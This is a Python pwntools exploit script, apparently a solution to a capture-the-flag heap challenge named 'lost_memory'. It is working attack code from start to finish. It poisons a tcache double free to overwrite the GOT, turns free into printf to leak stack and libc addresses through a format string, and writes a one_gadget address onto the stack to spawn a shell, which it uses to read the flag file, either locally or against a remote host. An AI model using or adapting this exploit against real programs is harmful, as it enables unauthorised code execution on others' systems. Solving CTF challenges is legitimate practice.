from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./lost_memory_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def alloc(_size):
    sla(b'choice:', b'1')
    sla(b'like?', str(_size).encode())

def write(_data):
    sla(b'choice:', b'2')
    sla(b'to write?', _data)

def sw_idx(_idx):
    sla(b'choice:', b'3')
    sla(b'write to', str(_idx).encode())

def free():
    sla(b'choice:', b'4')

def main():
    _printf_call = 0x401060
    _free_got = 0x404018
    _ptr = 0x4041c0
    sw_idx(0)
    alloc(0x100)
    sw_idx(1)
    alloc(0x100)
    free()
    sw_idx(0)
    free()
    sw_idx(0)
    write(p(_ptr + 8))
    alloc(0x100)
    alloc(0x100)
    payload = p(_free_got) + p(_free_got + 8) + p(_free_got + 0x10)
    payload += p((0x100 << 32) + 0x100) * (0x90 >> 3)
    payload += p(1) * 2
    payload += p((8 << 32) + 0x100)
    write(payload)
    sw_idx(1)
    payload = p(_printf_call)
    write(payload)
    sw_idx(3)
    alloc(0xa8)
    write(b'|%10$p|%13$p|')
    free()
    chall.recvuntil(b'|')
    _stack = int(chall.recvuntil(b'|')[:-1], 16)
    libc.address = int(chall.recvuntil(b'|')[:-1], 16) - 0x24083
    sw_idx(0)
    log.info(f"libc base: {hex(libc.address)}")
    log.info(f"stack: {hex(_stack)}")
    Rop = p(libc.address + 0xe3b01)
    payload = p(_stack + 8)
    payload += p((0x100 << 32) + 0x100) * (0x98 >> 3)
    payload += p(1) * 3
    payload += p((8 << 32) + 0x100)
    write(payload)
    sw_idx(1)
    write(Rop)
    sla(b'choice:', b'6')
    chall.sendline(b'cat flag.txt')
    check()

if __name__ == "__main__":
    main()
